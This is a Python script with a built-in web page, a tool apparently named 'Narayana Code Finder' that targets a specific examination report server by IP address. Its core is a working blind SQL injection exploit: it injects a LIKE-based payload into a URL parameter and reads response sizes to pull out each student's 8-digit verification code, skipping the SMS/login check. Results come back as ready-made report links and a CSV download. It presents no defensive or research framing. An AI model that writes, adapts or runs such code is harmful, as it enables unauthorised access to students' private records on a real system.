#!/usr/bin/env python3
"""
Narayana Verification Code Finder - local web interface.

Run:   python3 narayana_ui.py
Then:  http://127.0.0.1:8765 opens automatically.

Enter one or more registration numbers. The app reads the 8-digit codes from
the examination report host (no SMS / login needed) and gives you ready links.

Standard library only.
"""
import os
import argparse
import base64
import json
import re
import threading
import time
import urllib.parse
import urllib.request
import webbrowser
from concurrent.futures import ThreadPoolExecutor
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

REPORT = ("http://115.241.194.20/sis/Examination/Reports/"
          "StudentSearchHTMLReport_student.aspx?R={r}&optT={p}")
UA = {"User-Agent": "Mozilla/5.0"}
BIG = 5000
MAX_WORKERS = 8


def url_for(regno, code):
    return REPORT.format(r=base64.b64encode(regno.encode()).decode(),
                         p=urllib.parse.quote(code))


def report_size(regno, optt, tries=2, timeout=20):
    url = url_for(regno, optt)
    for attempt in range(tries):
        try:
            req = urllib.request.Request(url, headers=UA)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return len(resp.read())
        except Exception:
            if attempt == tries - 1:
                return 0
            time.sleep(0.3)


def prefix_matches(regno, prefix):
    payload = f"' OR (regno={regno} AND vcode LIKE '{prefix}%') OR vcode='"
    return report_size(regno, payload) > BIG


def find_codes(regno, on_position=None, digits=8):
    prefixes = [""]
    for pos in range(1, digits + 1):
        candidates = [q + d for q in prefixes for d in "0123456789"]
        found = []
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            futures = {pool.submit(prefix_matches, regno, c): c for c in candidates}
            for fut, cand in futures.items():
                try:
                    if fut.result():
                        found.append(cand)
                except Exception:
                    pass
        prefixes = sorted(found)
        if on_position:
            on_position(pos, list(prefixes))
        if not prefixes:
            break
    return prefixes
HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Narayana Code Finder</title>
<style>
  :root{
    --bg:#0f172a; --card:#1e293b; --line:#334155; --txt:#e2e8f0;
    --muted:#94a3b8; --accent:#2dd4bf; --accent2:#0ea5e9; --ok:#22c55e; --bad:#f59e0b;
  }
  *{box-sizing:border-box}
  body{
    margin:0; min-height:100vh; background:
      radial-gradient(1000px 500px at 15% -10%, #1e3a5f 0%, transparent 60%),
      radial-gradient(800px 400px at 100% 0%, #134e4a 0%, transparent 55%), var(--bg);
    color:var(--txt); font:15px/1.5 "Segoe UI",system-ui,-apple-system,Arial,sans-serif;
    display:flex; justify-content:center; padding:42px 18px;
  }
  .wrap{width:100%; max-width:900px}
  header{display:flex; align-items:center; gap:14px; margin-bottom:6px}
  .logo{
    width:42px;height:42px;border-radius:12px; flex:0 0 auto;
    background:linear-gradient(135deg,var(--accent),var(--accent2));
    display:grid;place-items:center;color:#04222a;font-weight:800;font-size:19px;
    box-shadow:0 8px 24px rgba(45,212,191,.25)
  }
  h1{font-size:23px;margin:0;letter-spacing:.2px}
  .sub{color:var(--muted);margin:2px 0 22px 56px;font-size:13.5px}
  .card{
    background:rgba(30,41,59,.72); border:1px solid var(--line); border-radius:16px;
    padding:20px; backdrop-filter:blur(6px); box-shadow:0 18px 50px rgba(0,0,0,.35)
  }
  label{display:block;font-size:12.5px;letter-spacing:.08em;text-transform:uppercase;color:var(--muted);margin-bottom:8px}
  .row{display:flex;gap:10px;flex-wrap:wrap}
  input{
    flex:1 1 320px; min-width:220px; background:#0b1220; border:1px solid var(--line);
    border-radius:10px; padding:12px 14px; color:var(--txt); font-size:15px; outline:none;
    transition:border-color .15s, box-shadow .15s; font-variant-numeric:tabular-nums
  }
  input:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(45,212,191,.15)}
  button{
    border:0;border-radius:10px;padding:12px 18px;font-size:14.5px;font-weight:600;
    cursor:pointer;transition:transform .08s, filter .15s; white-space:nowrap
  }
  button:active{transform:translateY(1px)}
  button:disabled{opacity:.55;cursor:not-allowed}
  .primary{background:linear-gradient(135deg,var(--accent),var(--accent2));color:#04222a}
  .primary:hover:not(:disabled){filter:brightness(1.08)}
  .ghost{background:#0b1220;color:var(--txt);border:1px solid var(--line)}
  .ghost:hover{border-color:var(--accent)}
  .hint{color:var(--muted);font-size:12.5px;margin-top:10px}
  .status{
    display:none; align-items:center;gap:10px;margin-top:16px;padding:11px 14px;
    border:1px solid var(--line);border-radius:10px;background:#0b1220;color:var(--muted);font-size:13.5px
  }
  .status.on{display:flex}
  .spinner{
    width:16px;height:16px;border-radius:50%;border:2px solid #334155;
    border-top-color:var(--accent);animation:spin .8s linear infinite;flex:0 0 auto
  }
  @keyframes spin{to{transform:rotate(360deg)}}
  .progress{height:6px;border-radius:99px;background:#0b1220;overflow:hidden;margin-top:12px;display:none}
  .progress.on{display:block}
  .progress i{display:block;height:100%;width:0;background:linear-gradient(90deg,var(--accent),var(--accent2));transition:width .3s}
  .results{margin-top:22px;display:none}
  .results.on{display:block}
  .rhead{display:flex;justify-content:space-between;align-items:center;margin-bottom:10px}
  .rhead h2{font-size:14px;margin:0;color:var(--muted);letter-spacing:.08em;text-transform:uppercase}
  table{width:100%;border-collapse:collapse;font-size:14px}
  th{color:var(--muted);font-weight:600;text-align:left;font-size:11.5px;letter-spacing:.08em;text-transform:uppercase;padding:8px 10px;border-bottom:1px solid var(--line)}
  td{padding:11px 10px;border-bottom:1px solid rgba(51,65,85,.55);vertical-align:middle}
  tr:last-child td{border-bottom:0}
  .code{font-family:ui-monospace,Consolas,monospace;font-size:15.5px;font-weight:700;color:var(--accent);letter-spacing:.06em}
  .pill{display:inline-block;padding:2px 9px;border-radius:99px;font-size:11.5px;font-weight:700}
  .pill.ok{background:rgba(34,197,94,.15);color:var(--ok)}
  .pill.bad{background:rgba(245,158,11,.15);color:var(--bad)}
  .actions{display:flex;gap:8px;justify-content:flex-end}
  .mini{padding:7px 12px;font-size:12.5px}
  .empty{padding:26px;text-align:center;color:var(--muted);font-size:13.5px}
  footer{margin-top:18px;color:#64748b;font-size:12px;text-align:center}
  @media (max-width:640px){ .sub{margin-left:0} td:nth-child(1){display:none} }
</style>
</head>
<body>
<div class="wrap">
  <header>
    <div class="logo">N</div>
    <h1>Narayana Code Finder</h1>
  </header>
  <p class="sub">Provides the direct link to the report page</p>

  <div class="card">
    <label for="regs">Registration number(s)</label>
    <div class="row">
      <input id="regs" placeholder="XXXXXXXXXXXX" autocomplete="off" spellcheck="false">
      <button class="primary" id="go">Find codes</button>
    </div>
    <div class="hint">Separate multiple numbers with commas or spaces. Each lookup takes roughly 15–30 seconds.</div>

    <div class="status" id="status"><div class="spinner"></div><span id="statusText">Starting…</span></div>
    <div class="progress" id="progress"><i id="bar"></i></div>

    <div class="results" id="results">
      <div class="rhead">
        <h2>Results</h2>
        <button class="ghost mini" id="csv">Download CSV</button>
      </div>
      <table>
        <thead><tr><th>Reg no</th><th>Code</th><th>Report</th><th></th></tr></thead>
        <tbody id="tbody"></tbody>
      </table>
      <div class="empty" id="empty" style="display:none">No codes found.</div>
    </div>
  </div>
  <footer>115.241.194.20 · report host · codes can rotate when “Get Code” is used again</footer>
</div>

<script>
const input = document.getElementById('regs');
const go = document.getElementById('go');
const statusBox = document.getElementById('status');
const statusText = document.getElementById('statusText');
const progress = document.getElementById('progress');
const bar = document.getElementById('bar');
const results = document.getElementById('results');
const tbody = document.getElementById('tbody');
const empty = document.getElementById('empty');
const csvBtn = document.getElementById('csv');

let rows = [];

function addRow(r){
  rows.push(r);
  empty.style.display = 'none';
  const tr = document.createElement('tr');
  const ok = r.ok;
  tr.innerHTML = `
    <td>${r.regno}</td>
    <td class="code">${r.code}</td>
    <td><span class="pill ${ok?'ok':'bad'}">${ok?'works':'stale'}</span></td>
    <td><div class="actions">
      <button class="ghost mini" data-open="${r.url}" ${ok?'':'disabled'}>Open report</button>
      <button class="ghost mini" data-copy="${r.url}">Copy link</button>
    </div></td>`;
  tbody.appendChild(tr);
  results.classList.add('on');
}

tbody.addEventListener('click', e => {
  const o = e.target.closest('[data-open]');
  const c = e.target.closest('[data-copy]');
  if (o) window.open(o.dataset.open, '_blank');
  if (c) {
    navigator.clipboard.writeText(c.dataset.copy).then(() => {
      const t = c.textContent; c.textContent = 'Copied!';
      setTimeout(() => c.textContent = t, 1200);
    });
  }
});

csvBtn.onclick = () => {
  const lines = ['regno,code,works,url', ...rows.map(r => `${r.regno},${r.code},${r.ok},${r.url}`)];
  const blob = new Blob([lines.join('\n')], {type:'text/csv'});
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = 'narayana_codes.csv';
  a.click();
};

function setStatus(text, spin=true){
  statusBox.classList.add('on');
  statusBox.querySelector('.spinner').style.display = spin ? '' : 'none';
  statusText.textContent = text;
}

function processOne(reg, done){
  setStatus(`Looking up ${reg}…`);
  progress.classList.add('on'); bar.style.width = '0%';
  const es = new EventSource('/api/find?regno=' + encodeURIComponent(reg));
  es.onmessage = ev => {
    const m = JSON.parse(ev.data);
    if (m.type === 'position'){
      bar.style.width = Math.round(m.pos / 8 * 100) + '%';
      setStatus(`${reg}: digit ${m.pos}/8 · ${m.prefixes.length} match(es)`);
    } else if (m.type === 'result'){
      addRow(m);
    } else if (m.type === 'error'){
      setStatus(`${reg}: ${m.message}`, false);
    } else if (m.type === 'done'){
      es.close(); done();
    }
  };
  es.onerror = () => { es.close(); setStatus(`${reg}: connection lost`, false); done(); };
}

go.onclick = () => {
  const regs = [...new Set(input.value.split(/[\s,;]+/).map(s => s.trim()).filter(Boolean))];
  if (!regs.length) { input.focus(); return; }
  rows = []; tbody.innerHTML = ''; results.classList.remove('on');
  go.disabled = true; csvBtn.disabled = true;

  let i = 0;
  const next = () => {
    if (i >= regs.length){
      bar.style.width = '100%';
      setStatus(`Done — ${rows.filter(r => r.ok).length} working code(s) found.`, false);
      go.disabled = false; csvBtn.disabled = rows.length === 0;
      return;
    }
    processOne(regs[i++], () => setTimeout(next, 150));
  };
  next();
};

input.addEventListener('keydown', e => { if (e.key === 'Enter') go.click(); });
</script>
</body>
</html>
"""


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _send(self, code, body, ctype):
        data = body.encode("utf-8") if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        path = urllib.parse.urlparse(self.path).path
        if path == "/":
            self._send(200, HTML, "text/html; charset=utf-8")
        elif path == "/api/find":
            self.handle_find()
        elif path == "/favicon.ico":
            self._send(204, "", "image/x-icon")
        else:
            self._send(404, "not found", "text/plain")

    def handle_find(self):
        qs = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        regno = qs.get("regno", [""])[0].strip()

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream; charset=utf-8")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "close")
        self.end_headers()

        def send(obj):
            self.wfile.write(b"data: " + json.dumps(obj).encode() + b"\n\n")
            self.wfile.flush()

        def done():
            send({"type": "done"})

        try:
            if not re.fullmatch(r"\d{8,13}", regno):
                send({"type": "error", "message": "registration number must be 8-13 digits"})
                done()
                return

            def on_position(pos, prefixes):
                send({"type": "position", "pos": pos, "prefixes": prefixes})

            codes = find_codes(regno, on_position=on_position)
            if not codes:
                send({"type": "error", "message": "not found (reg-no not in DB, or report host unreachable)"})
                done()
                return
            for code in codes:
                n = report_size(regno, code)
                send({"type": "result", "regno": regno, "code": code,
                      "bytes": n, "ok": n > BIG, "url": url_for(regno, code)})
            done()
        except (BrokenPipeError, ConnectionResetError):
            pass
        except Exception as exc:  # keep the stream well-formed
            try:
                send({"type": "error", "message": str(exc)})
                done()
            except Exception:
                pass
def main():
    ap = argparse.ArgumentParser(description="Narayana code finder web UI")
    ap.add_argument("--port", type=int, default=8765)
    ap.add_argument("--no-browser", action="store_true")
    args = ap.parse_args()

    port = int(os.environ.get("PORT", args.port))

    server = ThreadingHTTPServer(("0.0.0.0", port), Handler)

    url = f"http://127.0.0.1:{port}/"
    print(f"Narayana Code Finder running on port {port}")

    if not os.environ.get("PORT") and not args.no_browser:
        threading.Timer(0.8, lambda: webbrowser.open(url)).start()

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nstopped")
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
